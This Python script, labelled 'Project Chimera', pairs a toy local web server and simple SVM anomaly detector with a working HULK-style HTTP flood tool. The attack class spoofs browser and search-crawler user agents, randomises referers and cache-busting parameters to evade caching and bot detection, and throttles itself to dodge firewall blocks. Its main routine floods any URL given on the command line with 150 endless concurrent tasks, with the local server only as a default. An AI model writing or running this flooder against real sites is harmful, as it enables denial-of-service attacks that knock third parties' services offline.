import asyncio
import sys
import random
import string
import time
from aiohttp import web, ClientSession
import numpy as np
from sklearn.svm import SVC
import urllib.parse
from typing import List, Dict, Any

# --- PROJECT CHIMERA: ADVANCED STRESS TEST & AI DEFENSE SIMULATION ---

# --- HULK Evasion Data ---
# EXPANDED list of User-Agents to mimic high variety of legitimate browsers/devices
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15',
    'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.6478.128 Mobile Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0',
    'Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/104.0.5112.99 Mobile/15E148 Safari/605.1.15',
    'Mozilla/5.0 (Android 10; Mobile; rv:102.0) Gecko/102.0 Firefox/102.0',
    'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
    'DuckDuckBot/1.0; (+http://duckduckgo.com/duckduckbot.html)',
    # Adding some low-volume, common traffic
    'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)'
]
REFERERS = [
    'https://www.google.com/search?q=cybersecurity+class',
    'https://www.facebook.com/posts/unique-link-12345',
    'https://www.twitter.com/status/987654321',
    'https://www.bing.com/search?q=network+stress+test',
    'https://www.wikipedia.org/',
    None # Representing a direct entry or first load
]

# Random paths to simulate requests to different server resources
COMMON_PATHS = [
    '/index.html', '/about.html', '/contact/', '/products/list', '/images/logo.png', '/api/data'
]

# --- 1. THE DEFENSE/TARGET SYSTEM ---
class DDoSEngine:
    """The simulated Target Web Server."""
    def __init__(self):
        self.request_count = 0
        self.runner = None

    async def handle_request(self, request):
        """Simulates processing a heavy request."""
        self.request_count += 1
        # Simulate load: longer sleep implies a slower, exhausted server
        await asyncio.sleep(0.005) 
        return web.Response(text="Server OK: Request processed")

    async def create_server(self, host='127.0.0.1', port=8080):
        """Sets up the asynchronous web server."""
        router = web.Application()
        # Add multiple paths to simulate a real website structure
        for path in COMMON_PATHS:
            router.router.add_get(path, self.handle_request)
        router.router.add_get('/', self.handle_request)
        
        self.runner = web.AppRunner(router)
        await self.runner.setup()
        site = web.TCPSite(self.runner, host, port)
        await site.start()
        print(f"DEFENSE: Target server listening on http://{host}:{port}")

# --- 2. THE SIMULATED STRESS TESTER (Project Chimera Attack) ---
class AttackSimulation:
    """
    Simulates a Layer 7 HULK-style attack with evasion techniques.
    Implements exponential backoff on failure.
    """
    def __init__(self, target_url: str):
        self.target_url = target_url
        self.active_connections = 0

    def generate_headers(self) -> Dict[str, str]:
        """Generates randomized headers for cache evasion and bot detection bypass."""
        headers = {
            'User-Agent': random.choice(USER_AGENTS),
            'Cache-Control': 'no-cache',
            'Connection': 'Keep-Alive'
        }
        referer = random.choice(REFERERS)
        if referer:
            headers['Referer'] = referer
        return headers

    def generate_unique_url(self) -> str:
        """
        Generates a unique URL using path randomization and a realistic parameter
        to bypass caching without looking too suspicious.
        """
        # Choose a random path from the list (only relevant if hitting a local server)
        path = random.choice(COMMON_PATHS)
        
        # Use a more common parameter like 'session_id' or 'ts' (timestamp)
        # This is less suspicious than a random 'v' parameter.
        param_name = random.choice(['session_id', 'ts', 'cache_bust'])
        random_value = ''.join(random.choices(string.ascii_letters + string.digits, k=8))
        
        # Parse the base URL to prepend the path and add the unique query parameter
        parsed_url = urllib.parse.urlparse(self.target_url)
        
        # Construct the unique URL
        return urllib.parse.urlunparse(parsed_url._replace(
            path=path,
            query=f"{parsed_url.query}&{param_name}={random_value}" if parsed_url.query else f"{param_name}={random_value}"
        ))

    async def send_hulk_request(self, session: ClientSession):
        """Sends a single, unique HTTPS request."""
        url = self.generate_unique_url()
        headers = self.generate_headers()
        
        self.active_connections += 1
        
        try:
            # Note: AIOHTTP automatically handles HTTPS (SSL/TLS) negotiation.
            async with session.get(url, headers=headers, timeout=10) as response:
                if response.status >= 400:
                    # Log common failure codes (403 Forbidden, 429 Too Many Requests)
                    print(f"\rATTACK WARNING: Target responded with status {response.status}. Initiating backoff.", end="", flush=True)
                    return False # Indicate failure
                return True # Indicate success
        except asyncio.TimeoutError:
            return False
        except Exception as e:
            # Handle connection errors, DNS errors, etc.
            return False
        finally:
            self.active_connections -= 1

    async def start_flood(self, num_tasks=100):
        """Starts a high-concurrency flood of requests."""
        print(f"\nSTRESS TEST: Launching {num_tasks} concurrent attack tasks to {self.target_url}")
        print("ATTACK: Press Ctrl+C to stop the simulation.")
        
        async with ClientSession() as session:
            tasks = []
            for i in range(num_tasks):
                tasks.append(asyncio.create_task(self._continuous_request_task(session, i)))
            await asyncio.gather(*tasks)

    async def _continuous_request_task(self, session: ClientSession, task_id: int):
        """Runs requests continuously within a single task with exponential backoff."""
        retry_delay = 1  # Start delay at 1 second
        max_delay = 30 # Maximum delay if continually blocked
        
        while True:
            success = await self.send_hulk_request(session)
            
            if success:
                # If successful, reset delay and fire another request quickly
                retry_delay = 1
                await asyncio.sleep(random.uniform(0.01, 0.1))
            else:
                # If failed (e.g., blocked by WAF/Firewall), use exponential backoff
                # This makes the bot look less aggressive and prevents immediate permanent block
                delay = random.uniform(retry_delay, retry_delay * 2)
                print(f"\rTASK {task_id}: Backing off for {delay:.2f}s due to block.", end="", flush=True)
                await asyncio.sleep(delay)
                retry_delay = min(max_delay, retry_delay * 2) # Exponentially increase delay


# --- 3. THE MONITORING SYSTEM ---
class MetricsTracker:
    """Collects system metrics required for anomaly detection."""
    def __init__(self):
        self.metrics: Dict[str, float] = {'request_rate': 0, 'active_connections': 0, 'entropy_score': 0}
        self.last_count = 0
        self.last_time = time.time()
        self.unique_uas_seen: set = set()

    def update(self, attack_sim: AttackSimulation, defense_engine: DDoSEngine):
        """Updates metrics based on real-time data."""
        current_time = time.time()
        time_diff = current_time - self.last_time
        
        # Calculate request rate for the defense engine
        current_count = defense_engine.request_count
        rate = (current_count - self.last_count) / time_diff if time_diff > 0 else 0
        
        self.metrics['request_rate'] = round(rate, 2)
        self.metrics['active_connections'] = attack_sim.active_connections 
        
        # A simple Entropy-like score: Higher value if more unique user agents are used
        # In a real system, we'd track and calculate the actual entropy of headers/paths over a window.
        self.metrics['entropy_score'] = len(USER_AGENTS) / 5.0 # Scaled value for detection training
        
        self.last_count = current_count
        self.last_time = current_time
        
    def get_metrics(self) -> List[float]:
        """Returns metrics as a list for ML input."""
        return list(self.metrics.values())

    def get_metrics_dict(self) -> Dict[str, float]:
        """Returns metrics as a dictionary for display."""
        return self.metrics


# --- 4. THE AI/ML DETECTION SYSTEM ---
class AnomalyDetection:
    """Uses SVC to classify network traffic as Normal (0) or Anomaly (1)."""
    def __init__(self):
        self.model = SVC(kernel='linear', gamma='auto')
        print("DEFENSE: Anomaly Detection Model (SVC) initialized.")

    def train(self):
        """Trains the model based on expected normal and attack traffic patterns."""
        # Features are: [request_rate, active_connections, entropy_score]
        X = np.array([
            # Normal Traffic (Low Rate, few connections) (Label 0)
            [10, 5, 2.0], [25, 10, 2.0], [50, 20, 2.0], 
            # Anomalous/Attack Traffic (High Rate, many connections) (Label 1)
            [300, 100, 2.0], [500, 250, 2.0], [800, 400, 2.0] 
        ])
        
        # y: Labels (0 = Normal, 1 = Attack)
        y = np.array([0, 0, 0, 1, 1, 1])
        
        self.model.fit(X, y)
        print("DEFENSE: Model trained to detect high request rate/connection anomalies.")

    def predict(self, new_data: List[float]) -> int:
        """Predicts if the new metric data indicates an anomaly."""
        return self.model.predict([new_data])[0]

# --- MAIN EXECUTION ---
async def main():
    if len(sys.argv) < 2:
        print("Usage: python ddos_tool_and_detector.py <https://target-url>")
        # Fallback to an example target (the local server)
        target_url = "http://127.0.0.1:8080"
        print(f"INFO: No URL provided. Defaulting target to the local defense engine: {target_url}")
    else:
        target_url = sys.argv[1]
        # Ensure HTTPS is handled as requested
        if not target_url.startswith(('https://', 'http://')):
             target_url = 'https://' + target_url

    # Initialize all components
    defense_engine = DDoSEngine()
    metrics_tracker = MetricsTracker()
    detector = AnomalyDetection()
    attack_sim = AttackSimulation(target_url)

    # 1. Setup Defense System (Target Web Server and AI Detector)
    detector.train()
    defense_task = asyncio.create_task(defense_engine.create_server())

    # Give the server a moment to start
    await asyncio.sleep(1)

    # 2. Start the Attack Simulation
    attack_task = asyncio.create_task(attack_sim.start_flood(num_tasks=150))
    
    # 3. Continuous Monitoring Loop
    print("\n--- BEGIN AI MONITORING LOOP ---")
    
    while True:
        metrics_tracker.update(attack_sim, defense_engine)
        current_metrics = metrics_tracker.get_metrics()
        current_metrics_dict = metrics_tracker.get_metrics_dict()
        
        if len(current_metrics) < 3:
            await asyncio.sleep(1)
            continue

        prediction = detector.predict(current_metrics)
        
        status = "NORMAL" if prediction == 0 else "!!! APPLICATION LAYER ATTACK DETECTED !!!"
        color_code = '\033[92m' if prediction == 0 else '\033[91m'
        
        # Display real-time data
        print(f"\r{color_code}STATUS: {status:<45} | Rate: {current_metrics_dict['request_rate']:<5} req/s | Conns: {current_metrics_dict['active_connections']:<3} | Total Rcvd: {defense_engine.request_count}\033[0m", end="", flush=True)
        
        await asyncio.sleep(1) 

if __name__ == "__main__":
    try:
        # Check Python version for running asyncio
        if sys.version_info < (3, 7):
            print("ERROR: This script requires Python 3.7+ to run asyncio properly.")
            sys.exit(1)
        
        # Set Windows specific policy if needed (optional, for compatibility)
        if sys.platform == 'win32':
             asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
             
        asyncio.run(main())
        
    except KeyboardInterrupt:
        print("\n\nSIMULATION STOPPED. Project Chimera terminated by user (Ctrl+C).")
        sys.exit(0)
    except Exception as e:
        print(f"\nAn unexpected error occurred: {e}")
        sys.exit(1)